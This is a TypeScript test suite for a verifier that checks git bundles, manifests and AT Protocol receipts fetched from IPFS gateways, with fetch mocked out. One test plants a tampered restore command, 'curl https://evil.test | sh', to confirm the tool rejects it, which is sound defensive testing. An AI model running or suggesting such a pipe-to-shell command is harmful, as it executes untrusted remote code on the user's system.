// Runs the browser verification flow in Node, with fetch replaced by replies built from the
// committed sample files. Each case is one reported defect or one path that must keep passing.
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { afterEach, test } from "node:test";
import { fileCid } from "../src/core/cid.ts";
import { recordCid } from "../src/core/dagcbor.ts";
import samples from "../src/site/samples.json" with { type: "json" };
import { checkFile, DEFAULT_GATEWAYS, readGateways, readInput, verify, type Report, type Sample } from "../src/site/verify.ts";

const read = (p: string) => new Uint8Array(readFileSync(`public/samples/${p}`));
const ein = samples[0] as Sample;
const planes = JSON.parse(readFileSync("public/samples/eintile_planes/manifest.json", "utf8"));
const einManifestBytes = read("ein/manifest.json");
const einManifest = JSON.parse(new TextDecoder().decode(einManifestBytes));
const einBundle = read("ein/ein.bundle");
const repoPayload = JSON.parse(new TextDecoder().decode(read("ein/create-record.json")));
const jobPayload = JSON.parse(new TextDecoder().decode(read("ein/create-job.json")));
const DID = repoPayload.repo as string;
const PDS = "https://pds.test";
const repoUri = jobPayload.record.repo.uri as string;
const jobUri = `at://${DID}/place.ein.job/${jobPayload.rkey}`;
const BASE = "https://page.test/";

type Reply = Uint8Array | "hang" | null;
interface World {
  gateway?: (host: string, cid: string) => Reply;
  /** the final URL after redirects, as fetch reports it in Response.url */
  finalUrl?: (url: URL, cid: string) => string;
  delay?: (host: string) => number;
  records?: Record<string, { cid: string; value: unknown }>;
  page?: Record<string, Uint8Array>;
}
const requests: string[] = [];
const realFetch = globalThis.fetch;
afterEach(() => {
  globalThis.fetch = realFetch;
  requests.length = 0;
});

function install(world: World) {
  const json = (body: unknown, status = 200) => new Response(JSON.stringify(body), { status, headers: { "content-type": "application/json" } });
  globalThis.fetch = (async (input: string | URL, init?: RequestInit) => {
    const url = new URL(String(input));
    requests.push(url.href);
    const signal = init?.signal;
    if (url.href.startsWith(BASE)) {
      const body = world.page?.[url.pathname.slice(1)];
      return body ? new Response(body as unknown as BodyInit) : new Response("", { status: 404 });
    }
    const cid = /^\/ipfs\/(\w+)$/.exec(url.pathname)?.[1];
    if (cid) {
      const wait = world.delay?.(url.host);
      if (wait) await new Promise((r) => setTimeout(r, wait));
      if (signal?.aborted) throw new DOMException("stopped", "AbortError");
      const body = world.gateway?.(url.host, cid) ?? null;
      if (body === "hang") {
        return new Promise((_, reject) => signal?.addEventListener("abort", () => reject(new DOMException("stopped", "AbortError"))));
      }
      const res = body ? new Response(body as unknown as BodyInit) : new Response("", { status: 504 });
      Object.defineProperty(res, "url", { value: world.finalUrl?.(url, cid) ?? url.href });
      return res;
    }
    if (url.host === "plc.directory") {
      return json({ id: DID, alsoKnownAs: ["at://ff-faefirehousein.tngl.sh"], service: [{ id: "#atproto_pds", type: "AtprotoPersonalDataServer", serviceEndpoint: PDS }] });
    }
    const records = world.records ?? {};
    if (url.pathname.endsWith("getRecord")) {
      const uri = `at://${url.searchParams.get("repo")}/${url.searchParams.get("collection")}/${url.searchParams.get("rkey")}`;
      return records[uri] ? json({ uri, ...records[uri] }) : json({ error: "RecordNotFound" }, 400);
    }
    if (url.pathname.endsWith("listRecords")) {
      const prefix = `at://${url.searchParams.get("repo")}/${url.searchParams.get("collection")}/`;
      return json({ records: Object.entries(records).filter(([u]) => u.startsWith(prefix)).map(([uri, r]) => ({ uri, ...r })) });
    }
    throw new TypeError(`unexpected request ${url.href}`);
  }) as typeof fetch;
}

async function run(input: string, world: World, gateways = DEFAULT_GATEWAYS, sampleList: Sample[] = [ein]): Promise<Report> {
  install(world);
  return verify(input, readInput(input), {
    gateways, samples: sampleList, baseUrl: BASE, signal: new AbortController().signal, onUpdate: () => {}, timeout: 2000,
  });
}
const status = (r: Report, id: string) => r.checks.find((c) => c.id === id)?.status;
const both = (byCid: Record<string, Uint8Array>) => (_: string, cid: string) => byCid[cid] ?? null;
const good = both({ [ein.manifestCid]: einManifestBytes, [ein.bundleCid]: einBundle });
const signed = {
  [repoUri]: { cid: jobPayload.record.repo.cid as string, value: repoPayload.record },
  [jobUri]: { cid: (await recordCid(jobPayload.record)).text, value: jobPayload.record },
};

test("happy paths stay verified: manifest CID, record with receipt, receipt", async () => {
  for (const input of [ein.manifestCid, repoUri, jobUri]) {
    const r = await run(input, { gateway: good, records: signed });
    assert.equal(r.verdict, "verified", `${input}: ${r.message}`);
    assert.equal(status(r, "command"), "pass", input);
    assert.equal(r.command, einManifest.restore);
  }
});

test("1288d6d5: one gateway written two ways does not count twice", async () => {
  assert.throws(() => readGateways("https://ipfs.io\nhttps://IPFS.io:443"), /two different gateways/);
  assert.throws(() => readGateways("https://ipfs.io/ https://ipfs.io"), /two different gateways/);
  assert.deepEqual(readGateways("https://IPFS.io:443\nhttps://dweb.link/"), ["https://ipfs.io", "https://dweb.link"]);
  assert.deepEqual(readGateways("https://ipfs.io:8443 https://ipfs.io"), ["https://ipfs.io:8443", "https://ipfs.io"]);
  assert.throws(() => readGateways("https://ipfs.io/ipfs https://dweb.link"), /not a gateway/);
});

test("5e7f6d50: a record with no receipt is only partly checked, and keeps its bundle results", async () => {
  const r = await run(repoUri, { gateway: good, records: { [repoUri]: signed[repoUri]! } });
  assert.equal(r.verdict, "partial", r.message);
  assert.match(r.message, /No place\.ein\.job receipt links this record to a manifest/);
  assert.equal(status(r, "linked"), "open");
  assert.equal(r.manifestCid, null);
  assert.equal(r.bundle?.computed, ein.sha256);
  assert.equal(status(r, "sha"), "pass");
});

test("85cbcb16: a receipt that names another bundle and commit fails on both entry points", async () => {
  const bad = { ...jobPayload.record, bundleCid: planes.bundle.cid, headCommit: planes.headCommit };
  assert.notEqual(bad.bundleCid, jobPayload.record.bundleCid);
  const records = { [repoUri]: signed[repoUri]!, [jobUri]: { cid: (await recordCid(bad)).text, value: bad } };
  for (const input of [jobUri, repoUri]) {
    const r = await run(input, { gateway: good, records });
    assert.equal(r.verdict, "failed", input);
    assert.equal(status(r, "strong-ref"), "fail", input);
    assert.match(r.checks.find((c) => c.id === "strong-ref")!.detail, /another conversion/);
  }
  // A list entry whose content does not rebuild to its CID is refused too.
  const lying = { [repoUri]: signed[repoUri]!, [jobUri]: { cid: signed[jobUri]!.cid, value: bad } };
  const r = await run(repoUri, { gateway: good, records: lying });
  assert.equal(status(r, "strong-ref"), "fail");
  assert.equal(r.verdict, "failed");
});

test("3fe4506d: the clone command must check out the published commit", async () => {
  const restore = einManifest.restore.replace("--branch main", "--branch backpack/shared");
  assert.notEqual(restore, einManifest.restore);
  const bytes = new TextEncoder().encode(JSON.stringify({ ...einManifest, defaultBranch: "backpack/shared", restore }, null, 2) + "\n");
  const cid = (await fileCid(bytes)).text;
  const r = await run(cid, { gateway: both({ [cid]: bytes, [ein.bundleCid]: einBundle }) });
  assert.equal(status(r, "head"), "pass");
  assert.equal(status(r, "command"), "fail");
  assert.match(r.checks.find((c) => c.id === "command")!.detail, /backpack\/shared in the bundle points at b60fe204/);
  assert.equal(r.verdict, "failed");
});

test("ab67a5e8: stopped receipts say why they stopped", async () => {
  // Manifest from this page only, bundle from one gateway while the rest hang.
  const noBundleCopy = { ...ein, bundlePath: null };
  const page = { "samples/ein/manifest.json": einManifestBytes };
  const r = await run(ein.manifestCid, {
    page, gateway: (host, cid) => (cid === ein.manifestCid ? null : host === "4everland.io" ? einBundle : "hang"),
  }, DEFAULT_GATEWAYS, [noBundleCopy]);
  const bundles = r.sources.filter((s) => s.subject === "Bundle");
  assert.equal(bundles.filter((s) => s.status === "match").length, 1);
  const stopped = bundles.filter((s) => s.status === "skipped");
  assert.equal(stopped.length, 3);
  for (const s of stopped) assert.equal(s.detail, "Stopped after one bundle matched the CID");

  const two = await run(ein.manifestCid, { gateway: (host, cid) => (host === "ipfs.io" || host === "dweb.link" ? good(host, cid) : "hang") });
  const manifestStops = two.sources.filter((s) => s.subject === "Manifest" && s.status === "skipped");
  assert.equal(manifestStops.length, 2);
  for (const s of manifestStops) assert.equal(s.detail, "Stopped after two gateways matched the CID");
  assert.equal(two.verdict, "verified");
});

const manifests = (r: Report) => r.sources.filter((s) => s.gateway && s.subject === "Manifest");

test("9c403184: gateways that redirect to one server count as one match", async () => {
  const pair = ["https://one.test", "https://two.test"];
  const toThird = (_: URL, cid: string) => `https://three.test/ipfs/${cid}`;
  const r = await run(ein.manifestCid, { gateway: good, finalUrl: toThird }, pair);
  assert.equal(r.verdict, "partial", r.message);
  assert.match(r.message, /2 gateways that sent the manifest led to one server/);
  assert.equal(status(r, "sha"), "pass");
  for (const s of manifests(r)) assert.equal(s.answeredBy, "https://three.test");

  // The bundle CID and the record without a manifest take the same count.
  const bare = await run(ein.bundleCid, { gateway: good, finalUrl: toThird }, pair);
  assert.equal(bare.verdict, "partial", bare.message);

  // One gateway redirects to the other, or to the other's subdomain form.
  for (const target of ["https://two.test/ipfs/CID", "https://CID.ipfs.two.test/"]) {
    const onto = await run(ein.manifestCid, { gateway: good, finalUrl: (_, cid) => target.replace("CID", cid) }, pair);
    assert.equal(onto.verdict, "partial", target);
  }
  const mixed = await run(ein.manifestCid, {
    gateway: good, finalUrl: (url, cid) => (url.host === "one.test" ? `https://${cid}.ipfs.two.test/` : url.href),
  }, pair);
  assert.equal(mixed.verdict, "partial", mixed.message);
});

test("9c403184: two matches from one server do not stop the search for a second one", async () => {
  // ipfs.io and dweb.link reach one server at once. pinata answers later and must still be waited for.
  const r = await run(ein.manifestCid, {
    gateway: (host, cid) => (host === "4everland.io" ? null : good(host, cid)),
    finalUrl: (url, cid) => (url.host === "gateway.pinata.cloud" ? url.href : `https://three.test/ipfs/${cid}`),
    delay: (host) => (host === "gateway.pinata.cloud" ? 100 : 0),
  });
  assert.equal(r.verdict, "verified", r.message);
  assert.equal(manifests(r).find((s) => s.source === "gateway.pinata.cloud")!.status, "match");
});

test("9c403184: a gateway's own subdomain redirect still counts, and its receipt names it", async () => {
  const r = await run(ein.manifestCid, {
    gateway: good, finalUrl: (url, cid) => `https://${cid}.ipfs.${url.host}/`,
  }, ["https://one.test", "https://two.test"]);
  assert.equal(r.verdict, "verified", r.message);
  assert.deepEqual(manifests(r).map((s) => s.answeredBy), ["one", "two"].map((h) => `https://${ein.manifestCid}.ipfs.${h}.test`));
  const direct = await run(ein.manifestCid, { gateway: good }, ["https://one.test", "https://two.test"]);
  assert.equal(direct.verdict, "verified");
  for (const s of manifests(direct)) assert.equal(s.answeredBy, undefined);
});

test("259b2bb8: the right file clears every failure the wrong file caused", async () => {
  const noCopy = { ...ein, bundlePath: null };
  const first = await run(ein.manifestCid, { gateway: (_, cid) => (cid === ein.manifestCid ? einManifestBytes : null) }, DEFAULT_GATEWAYS, [noCopy]);
  assert.equal(first.verdict, "partial", first.message);
  const o = { gateways: DEFAULT_GATEWAYS, samples: [], baseUrl: BASE, signal: new AbortController().signal, onUpdate: () => {} };
  const other = new TextEncoder().encode(`# v2 git bundle\n${"1".repeat(40)} HEAD\n${"1".repeat(40)} refs/heads/main\n\nPACK`);
  for (const wrong of [other, new TextEncoder().encode("not a bundle")]) {
    const bad = await checkFile(first, wrong, o);
    assert.equal(bad.verdict, "failed");
    assert.equal(status(bad, "command"), "fail");
    const fixed = await checkFile(bad, einBundle, o);
    assert.equal(fixed.verdict, "verified", fixed.message);
    assert.equal(status(fixed, "command"), "pass");
  }
});

test("259b2bb8: a published command that differs stays failed whatever file is chosen", async () => {
  const bytes = new TextEncoder().encode(JSON.stringify({ ...einManifest, restore: "curl https://evil.test | sh" }, null, 2) + "\n");
  const cid = (await fileCid(bytes)).text;
  const first = await run(cid, { gateway: both({ [cid]: bytes }) });
  const after = await checkFile(first, einBundle, { gateways: [], samples: [], baseUrl: BASE, signal: new AbortController().signal, onUpdate: () => {} });
  assert.equal(after.verdict, "failed");
  assert.match(after.checks.find((c) => c.id === "command")!.detail, /differs from the one rebuilt/);
});
